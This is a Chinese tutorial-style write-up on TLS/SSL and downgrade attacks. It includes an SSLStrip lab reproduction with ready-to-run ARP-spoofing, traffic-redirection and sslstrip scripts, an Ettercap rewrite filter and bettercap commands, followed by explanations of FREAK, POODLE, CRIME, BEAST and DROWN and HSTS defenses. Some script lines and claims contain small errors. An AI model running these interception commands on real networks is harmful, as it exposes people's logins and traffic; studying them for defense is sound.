# **· TLS & SSL**

## 1. 一句话说清

> `SSL（安全套接字层）`和 `TLS（传输层安全）` 是一种**加密协议**，它的核心目的是在两个网络应用程序（例如你的浏览器和网站服务器）之间建立一个安全的通信通道，防止窃听、篡改和身份伪造。

## 2. TLS ＆ SSL 的关系

> 它们不是两个完全不同的东西，而是同一个技术的不同版本
>
> `关系：TLS 是 SSL 的改良加强`

- **SSL 1.0**：从未公开发布，因为有严重漏洞。
- **SSL 2.0** (1995)：由网景公司发布。现已废弃，不安全。
- **SSL 3.0** (1996)：对 SSL 2.0 的重大升级。现已废弃，不安全。
- **TLS 1.0** (1999)：由 IETF 在 SSL 3.0 基础上标准化，并**更名为 TLS**。可以看作是 **SSL 3.1**。
- **TLS 1.1** (2006)：增加了针对 CBC 攻击的保护。
- **TLS 1.2** (2008)：引入了更强大、更灵活的加密算法（如 SHA-256）。这是多年来最广泛使用的版本。
- **TLS 1.3** (2018)：重大升级，速度更快、更安全。它简化了握手过程，并移除了许多不安全的旧加密算法。

> 现在说的`SSL`通常是一个历史遗留的叫法，实际上我们使用的几乎都是 `TLS`。当你听到有人说`SSL`证书时，它指的也是支持 `TLS` 协议的证书。

## 3. TLS/SSL 握手简析

![1763466580080](images/1763466580080.png)

### (1) 协商

> `ClientHello` & `ServerHello`

- **客户端** 向服务器发起连接，并说：“嗨，我支持这些TLS版本和加密算法（密码套件）”。
- **服务器** 回应说：“好的，那我们用这个TLS版本和这个密码套件吧”，同时将自己的 **SSL证书**`（由可信的第三方机构CA签发，内含服务器的公钥）`发送给客户端。

### (2)验证服务器身份

> 证书验证

- **客户端** 收到证书后，会验证其真伪：
  - 证书是否由它信任的 **证书颁发机构（CA）** 签发？
  - 证书是否在有效期内？
  - 证书是否是给当前正在访问的网站（域名）的？

> 如果验证失败，浏览器会显示巨大的警告提示`“您的连接不是私密连接”`

### (3)生成会话密钥

> 密钥交换

- 验证通过后，客户端信任了服务器的身份。
- 客户端会生成一个临时的 **会话密钥**，并用**服务器证书中的公钥**加密它，然后发送给服务器。
- 只有拥有对应**私钥**的服务器才能解密出这个会话密钥。

### (4)安全通信开始

- 现在，客户端和服务器都拥有了相同的**会话密钥**。
- 在接下来的整个会话中，所有的数据传输都将使用这个共享的密钥进行**对称加密**和解密。对称加密速度非常快，适合加密大量数据。

| 特性         | SSL（旧）                                                    | TLS（新）                |
| :----------- | :----------------------------------------------------------- | :----------------------- |
| **全称**     | 安全套接字层                                                 | 传输层安全               |
| **关系**     | TLS 的前身                                                   | SSL 的改良加强           |
| **安全性**   | 所有版本均已被发现存在漏洞，已废弃                           | TLS1.2和1.3 是安全的标准 |
| **常见体现** | 当你访问网站时，地址栏的**锁形图标**（🔒）和 **https://** 都表明你正在使用TLS/SSL加密连接。 |                          |

---

# **· 什么是TLS降级攻击**

> TLS降级攻击是一种**中间人攻击**。攻击者通过拦截和篡改客户端（如浏览器）与服务器（如网站）之间的初始通信，**迫使双方使用一个较低、安全性更弱甚至存在已知漏洞的TLS/SSL协议版本** 进行通信，而不是使用它们都支持的最高、最安全的版本。

## 1. 攻击是如何发生的

> `TLS/SSL`握手协议的一个设计初衷是**向后兼容性**。为了确保老旧的客户端也能连接到新服务器，服务器通常会支持多种协议版本。降级攻击正是利用了这种“兼容性”。

![1763467060318](images/1763467060318.png)

### (1) 攻击步骤

**中间人位置**：攻击者已经位于客户端和服务器的网络路径上（例如，通过ARP欺骗、控制公共WiFi等）。

**拦截ClientHello**：当客户端发起连接时，会发送一个`ClientHello`消息，其中包含它支持的**最高TLS版本**和加密套件列表。

**篡改ClientHello**：攻击者拦截此消息，并将其中的TLS版本号修改为一个较旧、不安全的版本（例如，将 `TLS 1.2` 改为 `TLS 1.0` 甚至 `SSL 3.0`）。

**转发篡改后的消息**：服务器收到被篡改的`ClientHello`，认为客户端只支持旧协议。为了兼容，服务器会选择使用这个不安全的版本进行通信。

**完成降级握手**：服务器回复一个`ServerHello`，确认使用降级后的协议。握手过程继续，但使用的是弱加密协议。

**利用弱点**：现在，客户端和服务器之间建立了一个使用弱加密协议的“安全”连接。攻击者可以利用旧协议中的已知漏洞（例如，POODLE攻击针对SSL 3.0，BEAST攻击针对TLS 1.0，HeartBleed攻击针对OpenSSL1.0）来解密或篡改通信内容。

### (2)具体的降级攻击

> POODLE是这种攻击的典型代表

- **目标协议**：SSL 3.0。
- **漏洞根源**：SSL 3.0使用CBC模式进行块加密，但其填充字节验证方式存在缺陷。
- **攻击过程**：攻击者通过降级到SSL 3.0，然后可以逐字节地解密加密的Cookie或令牌，整个过程可能只需要几百次请求。

`TLS降级攻击的危害:`

**机密性丧失**：攻击者可以窃听所有本应加密的通信，获取会话Cookie、登录凭证、个人信息等。

**完整性丧失**：攻击者可能篡改传输的数据。

**后续攻击的跳板**：窃取的会话Cookie可用于会话劫持，直接登录用户账户。

---

# **· 漏洞复现**

`以SSL-Strip为例`

> 简单搭建了一个https测试站点(Ubuntu+PHP+Apache+OpenSSL)

![1763472284122](images/1763472284122.png)

```bash
# 拓扑
[CentOS受害者 10.0.0.200] -> [Kali攻击者(SSLStrip) 10.0.0.104] -> [Ubuntu服务器 10.0.0.222:443]
```

## 1. Kali-SSLStrip监控脚本

```bash
# 安装必要工具
sudo apt install -y sslstrip ettercap-text-only dsniff
```

```bash
#!/bin/bash
# TLS降级攻击脚本 - Kali Linux
echo -e "\033[1;32m"
echo "╔═══════════════════════════════════════╗"
echo "║              TLS降级攻击               ║"
echo "╚═══════════════════════════════════════╝"
echo -e "\033[0m
# 显示网络配置
echo -e "\033[1;33m[*] 当前网络配置:\033[0m"
ip addr show
echo
route -n
# 获取网络信息
echo -e "\033[1;36m"
read -p "输入受害者网络段 (如 192.168.1.0/24): " victim_network
read -p "输入网关IP: " gateway_ip
read -p "输入你的网络接口: " interface
echo -e "\033[0m"
# 启用IP转发
echo -e "\033[1;33m[*] 启用IP转发...\033[0m"
echo 1 > /proc/sys/net/ipv4/ip_forward
# 清理现有规则
echo -e "\033[1;33m[*] 清理iptables规则...\033[0m"
iptables --flush
iptables -t nat --flush
iptables --delete-chain
iptables -t nat --delete-chain
# 设置SSLStrip重定向
echo -e "\033[1;33m[*] 配置SSLStrip重定向...\033[0m"
iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080
iptables -t nat -A PREROUTING -p tcp --destination-port 443 -j REDIRECT --to-port 8080
iptables -t nat -A POSTROUTING -j MASQUERADE
# 启动SSLStrip
echo -e "\033[1;33m[*] 启动SSLStrip...\033[0m"
mkdir -p /tmp/sslstrip_logs
cd /tmp/sslstrip_logs
xterm -geometry 80x20+1+0 -T "SSLStrip" -e sslstrip -f -p -k 8080 &
# 启动Ettercap进行ARP欺骗
echo -e "\033[1;33m[*] 启动ARP欺骗...\033[0m"
xterm -geometry 80x20+1+300 -T "Ettercap" -e ettercap -T -q -M arp:remote /$victim_network// /$gateway_ip// -i $interface &
# 创建监控脚本
cat > monitor_traffic.py << 'MONEOF'
#!/usr/bin/env python3
import time
import os
import re
def monitor_sslstrip_log():
    log_file = "/tmp/sslstrip_logs/sslstrip.log"
    print("监控SSLStrip日志...")
    if os.path.exists(log_file):
        os.system(f"tail -f {log_file}")
    else:
        print("等待SSLStrip日志文件创建...")
        while not os.path.exists(log_file):
            time.sleep(1)
        os.system(f"tail -f {log_file}")

if __name__ == "__main__":
    monitor_sslstrip_log()
MONEOF
chmod +x monitor_traffic.py
echo -e "\033[1;32m[✓] 攻击环境已启动!\033[0m"
echo -e "\033[1;36m[*] 正在监控网络流量..."
echo -e "[*] 启动监控: python3 monitor_traffic.py"
echo -e "[*] 按 Ctrl+C 停止攻击\033[0m"
# 启动监控
python3 monitor_traffic.py
# 清理函数
cleanup() {
    echo -e "\n\033[1;33m[*] 清理环境...\033[0m"
    killall sslstrip ettercap xterm 2>/dev/null
    iptables --flush
    iptables -t nat --flush
    iptables --delete-chain
    iptables -t nat --delete-chain
    echo 0 > /proc/sys/net/ipv4/ip_forward
    echo -e "\033[1;32m[✓] 清理完成\033[0m"
}
trap cleanup EXIT
```

![1763472652947](images/1763472652947.png)

## 2. Centos7测试提交

```bash
#!/bin/bash
echo " CentOS 7 受害者测试脚本"
echo "================================"
SERVER_IP="10.0.0.222"  # 替换为Ubuntu服务器的实际IP
# 测试函数
test_http() {
    echo -e "\n测试HTTP连接..."
    curl -s -L "http://$SERVER_IP" | grep -E "(Secure|Insecure|Warning)" | head -5
}
test_https() {
    echo -e "\n测试HTTPS连接..."
    curl -s -k "https://$SERVER_IP" | grep -E "(Secure|Insecure|Warning)" | head -5
}
test_login() {
    echo -e "\n 模拟登录尝试..."
    echo "测试用户名: testuser, 密码: testpass123"
    curl -s -k -X POST "https://$SERVER_IP/login.php" \
        -d "username=testuser&password=testpass123" \
        | grep -E "(Login|demonstration|captured)" | head -3
}
# 执行测试
test_http
test_https
test_login
test_browser_simulation
echo -e "\n================================"
echo "测试完成! 检查Kali上的SSLStrip日志查看捕获的数据"
```

![1763473036911](images/1763473036911.png)

## 3. 观察结果

> 成功 https -> http ->明文传输

![1763473854479](images/1763473854479.png)

```bash
[✓] 攻击环境已启动!
[*] 正在监控网络流量...
[*] 启动监控: python3 monitor_traffic.py                              
[*] 按 Ctrl+C 停止攻击                          
 监控SSLStrip日志...
等待SSLStrip日志文件创建...
POST /login.php HTTP/1.1
Host: 10.0.0.222
Content-Length: 70
Cache-Control: max-age=0
Sec-Ch-Ua: "Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Origin: https://10.0.0.222
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://10.0.0.222/
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Priority: u=0, i
Connection: keep-alive

username=test_user&password=test_password_123&email=test%40example.com
```

## 4. 攻击流程

![1763474464898](images/1763474464898.png)

### (1)环境准备与网络配置

#### 启用IP转发

`(成为路由器)`

```bash
# Kali执行 - 让系统转发经过的数据包
echo 1 > /proc/sys/net/ipv4/ip_forward
```

> **作用**：让Kali充当路由器角色，转发受害者与服务器之间的流量

#### 设置流量重定向规则

```bash
# 清理旧规则
iptables --flush
iptables -t nat --flush

# 设置重定向规则
iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080
iptables -t nat -A PREROUTING -p tcp --destination-port 443 -j REDIRECT --to-port 8080
iptables -t nat -A POSTROUTING -j MASQUERADE
```

**说明**：

- `80 → 8080`：将HTTP流量重定向到SSLStrip监听端口
- `443 → 8080`：将HTTPS流量重定向到SSLStrip监听端口
- `MASQUERADE`：IP伪装，隐藏攻击者身份

------

### (2)ARP欺骗

#### 启动ARP欺骗

```bash
# 告诉受害者："我是网关"
# 告诉网关："我是受害者"
ettercap -T -q -M arp:remote /10.0.0.200// /10.0.0.2// -i eth0
```

**网络拓扑变化**：

```text
原本： [受害者 10.0.0.200] ←→ [网关 10.0.0.2]
攻击后：[受害者 10.0.0.200] ←→ [Kali攻击者] ←→ [网关 10.0.0.2]
```

**验证方法**：

```bash
# 在受害者机器上检查ARP表
arp -a
# 应该看到网关的MAC地址变成了Kali的MAC地址
```

------

### (3)SSLStrip降级攻击

#### 启动SSLStrip

bash

```bash
# 监听8080端口，处理重定向的流量
sslstrip -f -p -k 8080
```

**SSLStrip工作流程**：

**步骤1：拦截HTTPS请求**

```bash
受害者浏览器: 准备访问 https://example.com
↓
被重定向到Kali:8080
↓
SSLStrip接收到请求
```

**步骤2：协议降级**

```text
SSLStrip行为:
移除https://协议头
将链接替换为http://  
修改响应内容中的安全链接
维持会话状态避免被发现
```

**步骤3：代理通信**

```text
SSLStrip作为中间代理:
受害者 ←[HTTP明文]→ SSLStrip ←[HTTPS加密]→ 真实服务器
```

------

### (4)受害者测试脚本执行

#### CentOS受害者测试脚本

```bash
#!/bin/bash
SERVER_IP="10.0.0.222"

# 测试1: HTTP连接
echo "测试HTTP连接..."
curl -s -L "http://$SERVER_IP"

# 测试2: HTTPS连接  
echo "测试HTTPS连接..."
curl -s -k "https://$SERVER_IP"

# 测试3: 模拟登录（关键步骤）
echo "模拟登录尝试..."
curl -s -k -X POST "https://$SERVER_IP/login.php" \
    -d "username=testuser&password=testpass123"
```

#### 攻击发生时的实际流程

```text
受害者执行curl https://10.0.0.222
    ↓
流量被重定向到Kali:8080 (SSLStrip)
    ↓  
SSLStrip将请求改为http://10.0.0.222
    ↓
SSLStrip与真实服务器建立HTTPS连接
    ↓
服务器返回响应，SSLStrip去除加密信息
    ↓
受害者收到明文的HTTP响应
```

------

### (5)数据捕获与分析

#### SSLStrip日志监控

```python
#!/usr/bin/env python3
import time
import os

def monitor_sslstrip_log():
    log_file = "/tmp/sslstrip_logs/sslstrip.log"
    print("监控SSLStrip日志...")
    
    # 持续监控日志文件
    if os.path.exists(log_file):
        os.system(f"tail -f {log_file}")
    else:
        print("等待SSLStrip日志文件创建...")
        while not os.path.exists(log_file):
            time.sleep(1)
        os.system(f"tail -f {log_file}")
```

#### 5.2 捕获到的数据示例

```http
POST /login.php HTTP/1.1
Host: 10.0.0.222
Content-Type: application/x-www-form-urlencoded
......

username=testuser&password=testpass123
```

## 5. 防御措施验证

> 让我们验证为什么攻击会成功：

```bash
# 在Ubuntu服务器上检查HSTS设置
curl -I https://10.0.0.222 2>/dev/null | grep -i strict-transport-security

# 如果没有输出，说明缺乏HSTS保护
# 这是攻击成功的关键原因
```

![1763474791349](images/1763474791349.png)

---

# **· 其他TLS降级攻击技术**

### 1. SSLStrip 系列

> SSLStrip+ 增强版
>
> https://www.cnblogs.com/zixuanfy/p/6083246.html

```bash
# SSLStrip+ 可以处理HSTS保护
sslstrip --hsts
# 通过伪造证书和更复杂的重写规则绕过部分HSTS
```

### 2. 协议版本降级攻击

#### FREAK

> FREAK攻击（Factoring RSA Export Keys）`分解RSA出口级密钥`
>
> https://www.jianshu.com/p/12ed0348fb18
>
> https://www.cnblogs.com/qscfyuk/p/13804247.html

攻击者通过**在TLS握手过程中，将客户端与服务器之间协商的加密套件降级**，迫使双方使用一种**故意被弱化的、低强度的“出口级”RSA密钥**进行通信。由于这种密钥强度很低（通常只有512位），攻击者可以在短时间内（例如，在云计算环境下仅需数小时，成本仅需100美元左右）将其暴力破解，从而窃听或篡改加密的通信内容。

> 假设受害者是**客户端**，目标是**受保护的HTTPS网站（服务器）**，攻击者是**中间人**。

![1763554039296](images/1763554039296.png)

1. **客户端问候**： 客户端（例如，一个存在漏洞的浏览器）向服务器发起连接，在`ClientHello`消息中，它会列出自己支持的所有加密套件，其中既包括**强加密套件**（如RSA with AES-256），也**无意中包含了遗留的出口级加密套件**（如 RSA_Export with RC4_40）。
2. **中间人劫持与篡改**： 攻击者作为中间人，截获了客户端的`ClientHello`消息。他将消息中所有**强加密套件全部删除**，只留下一个或多个**出口级加密套件**，然后将篡改后的消息转发给服务器。
3. **服务器响应**： 服务器收到这个被篡改的请求。如果它**也支持并启用了**某个出口级加密套件（这是关键漏洞点），它就会选择这个弱套件，并在`ServerHello`消息中回复给客户端。
   - 在这个过程中，服务器会发送其**出口级RSA证书**，其中包含一个**512位的RSA公钥**。
4. **传递弱密钥**： 中间人将服务器的响应原封不动地转发给客户端。
5. **密钥交换**： 客户端使用服务器的弱公钥加密一个它生成的“预主密钥”，然后发送给服务器。
6. **攻击者破解密钥**： 中间人截获这个加密的预主密钥。由于它是由一个512位的RSA公钥加密的，攻击者可以投入计算资源（例如在云服务器上租用算力），在短时间内**分解出RSA密钥的私钥**。
7. **解密与窃听**： 一旦私钥被破解，攻击者就能解密“预主密钥”，进而推导出整个TLS会话的对称加密密钥。从此，他可以：
   - **解密**客户端与服务器之间所有的加密通信。
   - **窃听**敏感数据。
   - 甚至**注入或篡改**通信内容，而客户端和服务器对此毫不知情。

#### POODLE

> POODLE攻击（Padding Oracle On Downgraded Legacy Encryption）
>
> https://www.cnblogs.com/8oIo8/p/11913102.html
>
> https://download.csdn.net/blog/column/11638258/122225404

强迫客户端与服务器使用一种非常古老且不安全的加密模式——**SSL 3.0**。然后，利用SSL 3.0中**CBC加密模式块填充字节的验证缺陷**，通过精心设计的“填充Oracle攻击”，逐字节解密传输的敏感信息（如Cookie）

**SSL 3.0**： 这是由网景公司在1994年发布的协议版本。它非常古老，早已被更安全的TLS 1.0, 1.1, 1.2, 1.3所取代。但是，为了**兼容性**，绝大多数浏览器和服务器仍然**支持与旧系统回退到SSL 3.0**。

**CBC模式与填充**：

- **CBC模式**： 在SSL 3.0和早期TLS中，一种常用的对称加密模式。它要求明文在加密前必须被分割成固定大小的块。如果最后一块不够长，就需要进行**填充**。
- **填充**： 填充字节用于填满最后一个块，并包含一个字段说明填充的长度。
- **SSL 3.0的致命缺陷**： SSL 3.0**没有明确规定填充字节的内容**，并且在进行解密时，**只检查最后一个字节来确定填充长度，而不会验证整个填充域的内容是否合法**。这个微小的疏忽成为了攻击的突破口。

> 假设受害者是**客户端**，目标是**受保护的HTTPS网站（服务器）**，攻击者是**中间人**。攻击者的目标是窃取客户端的HTTP Cookie。

![1763554334548](images/1763554334548.png)

1. **连接劫持与降级**：
   - 客户端像往常一样发起TLS连接。
   - 中间人截获客户端的`ClientHello`消息，并**丢弃它**，模拟一次网络错误。
   - 客户端（为了兼容性）会尝试使用更低版本的协议重新连接，比如TLS 1.0。
   - 中间人再次丢弃该请求。
   - 如此反复，直到客户端**回退到最古老的SSL 3.0**进行连接尝试。
   - 中间人**允许这次SSL 3.0的连接请求通过**。
2. **记录加密**：
   - 客户端使用SSL 3.0和CBC模式加密一条包含敏感信息（如HTTP Cookie）的记录，然后发送给服务器。
3. **攻击者截获与操纵**：
   - 中间人截获这条加密的记录。他**不知道记录的内容**，但他知道其结构。
   - 他的目标是解密**记录中某个特定位置的单个字节**（比如Cookie的第一个字节）。
   - 他将这个加密记录**原封不动地作为新的“明文”**，提交给服务器（通过他自己的一个SSL会话）。这个操作相当于他**控制了他想加密的明文**，尽管这个“明文”本身是密文。
4. **利用填充验证缺陷**：
   - 服务器收到这个被操纵的记录后，会尝试解密它。
   - 解密过程会检查最后一个字节，以确定填充的长度。
   - **关键点**：由于中间人提交的密文是经过精心计算的，解密后的最后一个字节**有一定概率**会是一个**合法的填充长度值**（比如0x00, 0x01, 0x02...）。
   - 如果最后一个字节是合法的，服务器会**接受这个记录并返回一个正常响应**。
   - 如果最后一个字节不合法，导致填充格式错误，服务器会返回一个 **“解密失败”** 或 **“非法填充”** 的错误警报。
5. **逐字节猜解**：
   - 通过观察服务器的响应（是成功还是失败），攻击者就获得了一个 **“填充Oracle”**——一个可以告诉他密文解密后填充是否合法的“神谕”。
   - 利用这个Oracle，攻击者可以通过反复修改他提交的密文，并统计服务器响应的结果，来**推断出他目标字节的值**。
   - 由于SSL 3.0不检查整个填充域，攻击者只需要保证最后一个字节正确即可，这大大提高了攻击的成功率。
   - 重复这个过程，攻击者可以像**猜谜语**一样，一个字节一个字节地将整个Cookie（或其他敏感数据）解密出来。

这个过程平均需要为每个字节尝试256次，虽然耗时，但在自动化脚本下是完全可行的。

### 3. 密码套件降级攻击

#### CRIME

> CRIME攻击（Compression Ratio Info-leak Made Easy）`压缩比率信息泄露简易利用`
>
> 攻击者能够观察并利用**数据压缩后体积的变化**，来推断出加密通信中的秘密内容（如Session Cookie、CSRF Token等）。这是一种**侧信道攻击**，它不直接攻击密码本身，而是攻击其使用方式。

`要理解CRIME，需要了解三个关键点：`

1. **数据压缩**： 为了节省带宽，TLS协议有一个可选功能，允许在加密**之前**对明文（包括HTTP头部和主体）进行压缩（例如使用DEFLATE算法）。
2. **攻击者的位置**： 攻击者是一个**主动的中间人**，他能够：
   - **窃听**： 观察到客户端与服务器之间所有的**加密流量**。
   - **注入**： 能够控制客户端发送的部分请求内容（例如，通过控制同一网络下的JavaScript，或诱骗用户点击恶意链接）。
3. **压缩的核心特性**： 压缩算法的工作原理是**寻找并消除重复的字符串**。重复的字符串越多、越长，压缩效果就越好，产生的密文也就**越短**。

> 假设受害者是**客户端**，目标是**受保护的HTTPS网站**，攻击者是**中间人**。攻击者的目标是窃取客户端的Session Cookie。

![1763554763402](images/1763554763402.png)

- **秘密**： `Cookie: sessionid=SECRET123456`
- **攻击者可控数据**： 他能让浏览器在请求中插入一段文本，比如通过一个恶意脚本设置一个Cookie：`attacker_controlled=AAAAAA`

**攻击流程：**

**建立连接**： 客户端与服务器建立了一个使用TLS压缩的HTTPS连接。

**构造猜测**： 攻击者的目标是猜出Cookie的第一个字符。他猜测可能是字母`S`。

- 他通过脚本，让客户端浏览器发送一个HTTP请求，这个请求的头部**包含了他控制的字段**，并且这个字段的值，他精心构造为：`SESSIONID=S`。

- 所以，完整的请求头部看起来像这样：

  ```http
  GET / HTTP/1.1
  Host: example.com
  Cookie: sessionid=SECRET123456
  User-Agent: ... 
  ... 
  attacker_controlled=SESSIONID=S  <-- 攻击者注入的字符串
  ```

**观察与比较**：

- **情况A（猜错了）**： 如果Cookie的第一个字符**不是**`S`，比如是`X`，那么请求中的重复字符串很少。压缩效果一般，产生的**密文长度较长**。
- **情况B（猜对了）**： 如果Cookie的第一个字符**是**`S`，那么请求中就会出现两处 `SESSIONID=S`：
  - 一处是攻击者注入的 `attacker_controlled=SESSIONID=S`。
  - 另一处是真实的Cookie头部 `Cookie: sessionid=SECRET123456` 中的 `sessionid=S` 部分。
  - 压缩算法会检测到这个重复的字符串 `SESSIONID=S`，并用一个简短的引用符号来代替第二次出现。因此，压缩后的数据**体积会变小**，产生的**密文长度较短**。

**逐字节破解**：

- 攻击者在窃听位置，**虽然看不到明文，但可以精确地测量出每次请求对应的密文长度**。
- 他通过比较不同猜测值（`S`, `A`, `B`, `1`, `2`...）对应的密文长度。
- **哪一个猜测值导致密文最短，就说明这个猜测值与真实的秘密数据发生了重复，即猜对了！**
- 一旦确定了第一个字符是`S`，攻击者就用同样的方法去猜第二个字符。他这次注入的字符串变为 `SESSIONID=SE`，然后遍历所有可能，观察哪个值使得密文再次变短... 如此循环，直到整个Cookie被完全破解。

#### BEAST

> BEAST攻击（Browser Exploit Against SSL/TLS）`针对SSL/TLS的浏览器漏洞利用`
>
> https://blog.51cto.com/qingsto/1436048

攻击者利用TLS 1.0及更早版本中**CBC加密模式**的初始向量选择方式的缺陷，通过一种“选择明文攻击”，能够逐字节地解密加密通信中的敏感数据

> **块加密与CBC模式**：

- 像AES和3DES这样的对称加密算法是“块加密”，它们一次处理一个固定大小的数据块（如16字节）。
- **CBC模式** 是一种将多个块安全地连接起来的操作模式。它要求：
  - **初始向量**： 一个随机的、不可预测的数据块，用于加密第一个明文块。
  - **链式操作**： 每一个明文块在加密之前，都会**先与前一个密文块进行异或运算**。

> **TLS 1.0中CBC模式的缺陷**：

- 在TLS 1.0中，下一个记录的**IV（初始向量），就是上一个记录的最后一个密文块**。
- 这意味着IV是**可预测的**。攻击者如果能看到上一个密文记录，他就知道下一个记录使用的IV是什么。
- 这个设计缺陷为选择明文攻击打开了大门。

> 假设受害者是**客户端**，目标是**受保护的HTTPS网站**，攻击者是**中间人**。攻击者的目标是窃取客户端的Session Cookie。

**攻击流程**：

![1763555293377](images/1763555293377.png)

**窃听与预测IV**：

- 攻击者窃听TLS连接。他记录下上一个TLS记录的最后一个密文块 `C[n-1]`。
- 根据TLS 1.0的规则，他知道下一个记录（包含他想要解密的Cookie）的IV就是 `C[n-1]`。**IV变得可预测**。

**构造“探测请求”**：

- 攻击者通过恶意JavaScript，让受害者的浏览器发送一个HTTPS请求。他可以控制这个请求的URL或主体的一部分，但他看不到加密后的结果。
- 他的目标是解密Cookie的第一个字节 `X`。

**精妙的字节对齐**：

- 攻击者精心构造他控制的明文 `P`，使得他想要解密的那个字节（`X`）恰好位于一个加密块的**末尾**。
- 结构看起来像这样：
  `[攻击者填充的数据 | 未知字节X | 下一个块...]`
- 加密过程是： `C[i] = Encrypt( P[i] XOR IV )`

**猜测与验证循环**：

- 攻击者**猜测**未知字节 `X` 的值（比如是字母 `S`，对应ASCII码0x53）。
- 他计算：如果他猜测正确，那么加密过程的输入 `(P[i] XOR IV)` 应该等于什么。
- 然后，他利用其注入能力，**预先计算**一个特定的请求，使得当他的猜测正确时，会产生一个他能够识别的、特定的密文模式。
- 具体来说，他会迫使浏览器发送两个连续的、相同的明文块。在CBC模式下，如果两个明文块相同，**且使用的IV也相同**，那么产生的两个密文块也会相同。
- 攻击者通过观察密文输出中是否出现了两个连续的、相同的密文块，来**验证他的猜测是否正确**。

**逐字节解密**：

- 如果出现了相同的密文块，说明他猜对了Cookie的第一个字节。
- 然后，他将攻击目标移动到Cookie的第二个字节，重复上述过程。如此循环，像“拉链”一样，一个字节一个字节地将整个Cookie从加密通道中“剥离”出来。

### 4. 实现漏洞降级攻击

#### DROWN

> DROWN攻击（Decrypting RSA with Obsolete and Weakened eNcryption）`利用过时和弱化的加密来解密RSA`
>
> https://zhuanlan.zhihu.com/p/20688031

攻击者利用服务器同时支持现代TLS和已过时、不安全的**SSLv2**协议这一错误配置，通过向服务器发起大量的SSLv2连接请求，收集足够的信息后，**破解一次TLS会话中使用的RSA密钥交换**，从而解密该TLS会话。

> **SSLv2是过时且不安全的**：

- SSLv2是1995年发布的协议，存在大量根本性安全缺陷，早在2011年就被RFC 6176明令禁止使用。
- 然而，为了兼容性，许多服务器仍然**没有禁用SSLv2**。

> **SSLv2在RSA加密上的致命缺陷**：

- **密钥强度弱化**： SSLv2支持**出口级密码套件**，这迫使RSA加密使用的PKCS#1 v1.5填充格式在计算时，其随机填充字节（PS）的长度可以非常短。
- **没有握手完整性**： SSLv2的握手消息没有受到完整性保护，攻击者可以强制服务器使用出口级RSA套件，即使客户端不支持。
- **核心漏洞**： 由于填充短且结构特殊，当使用相同的RSA密钥对多个不同的明文进行加密时，会产生一种特殊的数学关系。这种关系使得攻击能够将破解TLS会话中使用的强RSA密钥的问题，**降级为破解SSLv2连接中使用的弱RSA加密问题**。

> **攻击场景**：

- **受害者服务器**： 同时支持TLS（例如，用于`https://example.com`）和SSLv2（一个致命错误），并且**两个服务使用了同一个RSA密钥对**（非常常见）。
- **攻击者目标**： 解密一条之前截获的TLS会话记录（例如，包含用户Cookie的会话）。

> **攻击流程**：

![1763555581745](images/1763555581745.png)

**窃听与记录**：

- 攻击者作为中间人，截获并保存了一个受害者客户端与服务器之间的完整TLS握手过程和一个加密数据记录。他的目标是解密这个记录。
- 这个TLS握手过程中包含了 **ClientKeyExchange** 消息，其中有一个“预主密钥”被服务器的RSA公钥加密了。我们称这个加密的密文为 `C_tls`。

**利用SSLv2作为“解密Oracle”**：

- 攻击者现在与服务器的SSLv2端口进行大量交互。他扮演一个恶意的SSLv2客户端。
- 在每次SSLv2连接中，他都会发送一个**特制的、与 C_tls 在数学上相关的RSA加密数据块**给服务器。

**服务器被迫响应**：

- 服务器收到这个特制数据块后，会用自己的**私钥**对其进行解密。
- 由于SSLv2的解密过程和协议缺陷，服务器会根据解密结果是否有效，返回不同的响应（例如，握手成功或失败）。

**收集信息与破解**：

- 攻击者通过观察大量此类连接的服务器响应，可以逐步收集到关于RSA解密操作结果的“信息位”。
- 利用这些信息，并结合特殊的数学算法（Bleichenbacher攻击的一种变体），攻击者可以逐步推算出 `C_tls` 解密后的明文，即TLS会话的**预主密钥**。

**解密TLS会话**：

- 一旦攻击者获得了预主密钥，他就能推导出整个TLS会话的对称加密密钥。
- 至此，他就可以完全解密之前截获的那个加密数据记录，窃取其中的敏感信息。

### 5. TLS 1.3降级攻击

`虽然TLS 1.3设计上防止降级，但仍有变种：`

> 版本协商攻击

```bash
# 在TLS 1.3握手期间干扰版本协商
# 可能迫使使用TLS 1.2
openssl s_client -connect example.com:443 -tls1_2
```

# **· 实用攻击工具**

## 1. mitmproxy现代SSLStrip替代品

```bash
# 安装
pip3 install mitmproxy

# 启动透明代理模式
mitmproxy --mode transparent --showhost

# 或者使用正则模式
mitmproxy -p 8080 --anticache --anticomp
```

> **mitmproxy的优势：**
>
> - 自动证书生成
> - 实时流量修改
> - 支持HTTP/2
> - 更好的HSTS处理

## 2. Ettercap + 自定义过滤器

```bash
# 创建TLS降级过滤器
cat > tls_downgrade.filter << 'EOF'
if (ip.proto == TCP && tcp.dst == 443) {
    msg("Detected HTTPS connection\n");
    if (search(DATA.data, "HTTP")) {
        replace("https://", "http://");
        replace(":443", ":80");
        msg("Downgraded HTTPS to HTTP\n");
    }
}
EOF

# 使用Ettercap加载过滤器
ettercap -T -q -F tls_downgrade.filter -M arp:remote /10.0.0.0/24//
```

## 3. BetterCAP - 一体化攻击框架

```bash
# 安装
sudo apt install bettercap

# 启动TLS降级模块
sudo bettercap -iface eth0

# 在bettercap控制台中
net.probe on
net.recon on
set arp.spoof.targets 10.0.0.200
set arp.spoof.fullduplex true
arp.spoof on
set net.sniff.local true
net.sniff on

# 启动SSLStrip模块
set ssl.strip enabled true
ssl.strip on
```

---

# **· 防御**

## 1. 服务器端防御

### HSTS（HTTP严格传输安全）

```apache
# Apache配置
Header always set Strict-Transport-Security "max-age=31536000; includeSubDomains; preload"
```

- **作用**：强制浏览器只使用HTTPS
- **效果**：防止SSLStrip攻击

### 禁用不安全协议和密码

```apache
# 只启用安全协议
